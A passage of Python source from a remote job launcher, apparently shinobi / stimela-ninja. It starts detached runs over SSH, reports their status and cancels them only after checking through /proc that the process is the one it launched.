            raise ValueError(f"{name!r} is not a valid environment variable name -- it is emitted into an `export`, so anything else would be shell syntax rather than a setting")
        env_snippet += f"export {name}={shlex.quote(value)}; "

    missing_launcher = f"launcher {launcher[0]!r} not found in remote environment"
    preflight = (
        f"(cd {shlex.quote(remote.path)} || exit 1; "
        f"{venv_snippet}{env_snippet}"
        f"type -P -- {shlex.quote(launcher[0])} >/dev/null 2>&1 || "
        f"{{ printf '%s\\n' {shlex.quote(missing_launcher)} >&2; exit 127; }}) >/dev/null || exit $?; "
    )

    inner = f"cd {shlex.quote(remote.path)}; {venv_snippet}{env_snippet}exec -- {shlex.join(launcher)} {shlex.quote(remote_target)} {shlex.join(argv)}"
    # The listener before the trap: `cancel_command` takes the trap as the sign
    # that the pipe is there. The launcher must not inherit the pipe, or
    # whatever it leaves behind would keep the listener waiting.
    wrapped = (
        f"{_launch_token(launch_id)}shinobi_signalled=; {_LISTENER}; trap shinobi_signalled=1 TERM; "
        f'({inner}) {_CANCEL_FD}>&-; echo "$? {launch_id}${{shinobi_signalled:+ signalled}}" > {shlex.quote(exit_path)}'
    )
    # POSIX mode before bash 5.1 has no `>(...)`, and the wrapper would not even
    # parse. `env` execs bash, so the pid and argv are what they were.
    remote_cmd = f"{preflight}setsid env -u POSIXLY_CORRECT bash -c {shlex.quote(wrapped)} </dev/null >{shlex.quote(log_path)} 2>&1 & echo $!"

    proc = _ssh(remote.host, remote_cmd)
    if proc.returncode != 0:
        raise BackendError(f"could not launch on {remote.host}: {proc.stderr.strip()}")
    pid = proc.stdout.strip()
    if not pid.isdigit():
        raise BackendError(f"unexpected launch output from {remote.host}: {proc.stdout!r} {proc.stderr!r}")

    return RemoteHandle(
        host=remote.host,
        path=remote.path,
        pid=pid,
        log_file=log_file,
        exit_file=exit_file,
        launched_at=launched_at,
        launch_id=launch_id,
        wrapper_version=WRAPPER_VERSION,
    )


def status_ssh(handle: dict[str, Any]) -> str:
    """Report a detached `--remote` run's progress, reconstructed fresh
    from `handle` (host/path/pid/log_file/exit_file) with a single ssh
    round-trip -- no persistent process, same contract as `status_slurm`.

    The probe itself lives in `offload.tracking`, which needs the state as
    a value rather than a sentence (`stimela-ninja runs` aligns a column on it,
    `stimela-ninja logs --follow` waits for it to stop being RUNNING). This stays
    the one-line rendering it has always been, pointing at the log where
    there is something to go and read.
    """
    from shinobi.offload.tracking import probe_ssh

    state = probe_ssh(handle)
    if state.state == "RUNNING":
        return "RUNNING"
    if state.detail.startswith(("malformed handle", "exit file")):
        return f"UNKNOWN -- {state.detail}"
    see = f"see {handle['path']}/{handle.get('log_file')}"
    if state.state == "FINISHED":
        return "FINISHED (success)" if state.exit_code == 0 else f"FINISHED (exit {state.exit_code}) -- {see}"
    return f"UNKNOWN -- {see}"


def cancel_command(pid: str, launch_id: str, exit_path: str, wait: int) -> str:
    """The remote shell text that verifies one launch and then asks it to
    stop, printing one `_CANCEL_LINE`.

    It works from inside `/proc/<pid>`, which stays that process's: once the
    process has exited everything there fails, even if the pid is reused. The
    process must belong to this user, be `bash -c '<launch token>...'`
    exactly, lead its own process group and session (a forked subshell has
    the same argv but does not), and already catch SIGTERM: signalled any
    earlier, the wrapper would die without recording an exit status. The
    request then goes to the pipe that same process holds, and the run's own
    listener signals its group. Nothing here signals anything.

    An exit status counts only if the record names this launch and the
    launch's process has exited, which it gets a few seconds to do. A run
    with one is reported and not asked to stop. After asking, this waits up
    to `wait` seconds for one. It cannot tell when the listener has acted on
    the request, only that the request was delivered to it.

    It runs in a login shell, whose profile may have set options, an ERR trap
    or `IFS`.

    `pid` is interpolated unquoted and must have been validated.
    """
    m = _CANCEL_MARK
    return (
        f"set +eu; trap - ERR; unset IFS; trap '' PIPE; x={shlex.quote(exit_path)}; p={int(pid)}; want={shlex.quote(_launch_token(launch_id))}; t={int(wait)}; asked=; "
        # `x` is read from inside /proc/<pid>, so it must not be relative.
        "case $x in /*) ;; *) x=$PWD/$x ;; esac; "
        f"form='^[0-9]{{1,3}} {launch_id}( signalled)?$'; "
        f'say() {{ echo "{m} $*"; exit 0; }}; '
        'recorded() { [ -s "$x" ] || return 1; r=; read -r -n 64 r 2>/dev/null < "$x"; [[ $r =~ $form ]] || say ${asked}MISRECORD; }; '
        "running() { a0=; a1=; a2=; { IFS= read -r -d '' a0 && IFS= read -r -d '' a1 && IFS= read -r -d '' a2; } 2>/dev/null < cmdline; "
        '[ "$a0" = bash ] && [ "$a1" = -c ] && [ "${a2:0:${#want}}" = "$want" ]; }; '
        'ended() { recorded || return 1; n=0; while [ -n "$at" ] && running; do [ "$n" -lt 5 ] || say ${asked}CONFLICT; sleep 1; n=$((n+1)); done; '
        'case $r in *signalled) say STOPPED "${r%% *}" ;; *) say FINISHED "${r%% *}" ;; esac; }; '
        'no() { ended; say "$@"; }; '
        'gone() { kill -0 -- "-$p" 2>/dev/null && no ORPHANED; no GONE; }; '
        "[ -r /proc/self/cmdline ] || say UNSUPPORTED; "
        'at=; cd "/proc/$p" 2>/dev/null && at=1; '
        "ended; "
        '[ -n "$at" ] || gone; '
        "[ -O . ] || no MISMATCH owner; "
        "running || no MISMATCH argv; "
        # Everything up to the last `) ` is the pid and the command name.
        "st=; IFS= read -r st 2>/dev/null < stat; st=${st##*) }; set -- $st; "
        '{ [ "$3" = "$p" ] && [ "$4" = "$p" ]; } || no MISMATCH leader; '
        # SIGTERM is 15, so bit 14 of the caught-signal mask.
        'g=; while read -r k v; do [ "$k" = SigCgt: ] && g=$v; done 2>/dev/null < status; '
        '{ [ -n "$g" ] && [ $(( 0x${g: -4} & 0x4000 )) -ne 0 ]; } || no MISMATCH trap; '
        f"echo cancel 2>/dev/null > fd/{_CANCEL_FD} || {{ running && no UNHEARD; gone; }}; "
        "asked='REQUESTED '; "
        'i=0; until [ "$i" -ge "$t" ] || recorded; do sleep 1; i=$((i+1)); done; '
        "no REQUESTED"
    )


def _cancel_refusal(marker: str, host: str, pid: str, exit_path: str) -> str:
    """What a refusal marker from `cancel_command` means, for the operator."""
    reasons = {
        "GONE": f"no process {pid} was found there and {exit_path} holds no exit status: the run may have been killed outright, or {host} may not reach the machine it was launched on",
        "ORPHANED": f"process {pid} is gone without recording an exit status, but processes remain in the process group the run used; look at group {pid} on the host to see whether they are the run's",
        "UNSUPPORTED": "cancelling needs a readable /proc there to verify the run's process",
        "UNHEARD": f"process {pid} there is this launch, but it did not take the request to stop. Stop it on the host yourself: `kill -- -{pid}` signals its process group",
        "CONFLICT": f"{exit_path} holds this launch's exit status, but its process {pid} is still running; look at both on the host",
        "MISRECORD": f"{exit_path} does not hold an exit status of this launch, so the handle or that file is wrong",
        "MISMATCH owner": f"process {pid} there could not be confirmed to belong to the user you log in as",
        "MISMATCH argv": f"process {pid} there could not be confirmed as this launch: if the run was launched only a moment ago it may still be starting, so try again; otherwise the pid may have been reused by another process",
        "MISMATCH leader": f"process {pid} there could not be confirmed to lead its own process group and session, as a launch's own process does",
        "MISMATCH trap": f"process {pid} there could not be confirmed to handle SIGTERM: if the run was launched only a moment ago it may still be starting, so try again",
    }
    if marker.startswith("REQUESTED "):
        return f"asked the run on {host} to stop, but whether it did is not known: {reasons[marker.removeprefix('REQUESTED ')]}"
    return f"not cancelled on {host}: {reasons[marker]}. Nothing was signalled"


def cancel_ssh(handle: dict[str, Any], *, launch_id: str, wait: int = 30) -> CancelResult:
    """Ask the detached run of launch `launch_id` to stop, by SIGTERM to its
    process group, and wait up to `wait` seconds for its exit status.

    This is one ssh round trip that verifies the process before asking it to
    stop (see `cancel_command`). The outcome is `STOPPED` when the run ended
    after it was signalled, by this call or an earlier one, `FINISHED` when it
    ended without being signalled, and `REQUESTED` when it had not ended in
    time. The run signals itself when it reads the request, so `REQUESTED` does
    not say that it already has. `STOPPED` says the launcher exited, not that
    everything it started did: judge that by the exit status, which repeating
    the call reports again.

    Only the launcher is signalled, so it must tear its own work down on
    SIGTERM, as `stimela-ninja run` does; a launcher that does not leaves the tools it
    started in sessions of their own running. A downstream CLI that keeps its
    own handles may call this directly.

    Raises:
        BackendError: The run cannot be cancelled, in which case nothing was
            signalled and the message says so; or it was asked to stop but the
            evidence of what became of it is contradictory; or the host gave no
            usable answer, and it may or may not have been signalled.
        ValueError: `wait` is not an integer from 0 to `MAX_CANCEL_WAIT`.
    """
    if type(wait) is not int or not 0 <= wait <= MAX_CANCEL_WAIT:
        raise ValueError(f"wait must be an integer from 0 to {MAX_CANCEL_WAIT}, got {wait!r}")

    def malformed(key: str, expected: str) -> BackendError:
        return BackendError(f"malformed handle: {key!r} must be {expected}, got {handle.get(key)!r}; nothing was signalled")

    if not is_launch_id(launch_id) or handle.get("launch_id") != launch_id:
        raise malformed("launch_id", f"the launch id being cancelled ({launch_id!r})")
    version = handle.get("wrapper_version", 0)
    if type(version) is not int or version < 0:
        raise malformed("wrapper_version", "a non-negative integer")
    if version == 0:
        raise BackendError("this run was launched without support for being cancelled, so its process cannot be verified; stop it on the host yourself. Nothing was signalled")
    if version != WRAPPER_VERSION:
        raise BackendError(f"this run was launched by a newer stimela-ninja (wrapper version {version}); cancel it with that version. Nothing was signalled")
    host, path, pid, exit_file = (handle.get(key) for key in ("host", "path", "pid", "exit_file"))
    # `fullmatch`, because `$` would accept a trailing newline.
    if not isinstance(host, str) or not _SAFE_HOST.fullmatch(host):
        raise malformed("host", "a plain [user@]hostname")
    # Never 1, nor a number a 32-bit pid would wrap to 1: `kill -- -1` signals
    # every process the user has.
    if not isinstance(pid, str) or not _CANCEL_PID.fullmatch(pid) or not 2 <= int(pid) < 2**31:
        raise malformed("pid", "a process id of at least 2, as a string")
    if not isinstance(path, str) or not path or "\0" in path:
        raise malformed("path", "a non-empty path")
    if not isinstance(exit_file, str) or exit_file in ("", ".", "..") or "/" in exit_file or "\0" in exit_file:
        raise malformed("exit_file", "a plain file name")

    exit_path = f"{path.rstrip('/')}/{exit_file}"
    unknown = "the run may or may not have been signalled; `stimela-ninja status` shows what became of it"
    try:
        proc = _ssh(host, cancel_command(pid, launch_id, exit_path, wait))
    except UnicodeDecodeError:
        raise BackendError(f"no usable answer from {host} (its output was not text): {unknown}") from None
    except (OSError, UnicodeEncodeError) as exc:
        raise BackendError(f"could not run ssh: {exc}; nothing was signalled") from None
    answers = [match for match in map(_CANCEL_LINE.fullmatch, proc.stdout.splitlines()) if match]
    if proc.returncode != 0 or not answers:
        said = " ".join(proc.stderr.split())
        raise BackendError(f"no usable answer from {host} (ssh exit status {proc.returncode}{': ' + said if said else ''}): {unknown}")
    # The markers with an exit status are spelled as the outcomes are.
    outcome, code, other = answers[-1].groups()
    if outcome:
        return CancelResult(outcome, int(code))
    if other == "REQUESTED":
        return CancelResult(REQUESTED)
    raise BackendError(_cancel_refusal(other, host, pid, exit_path))
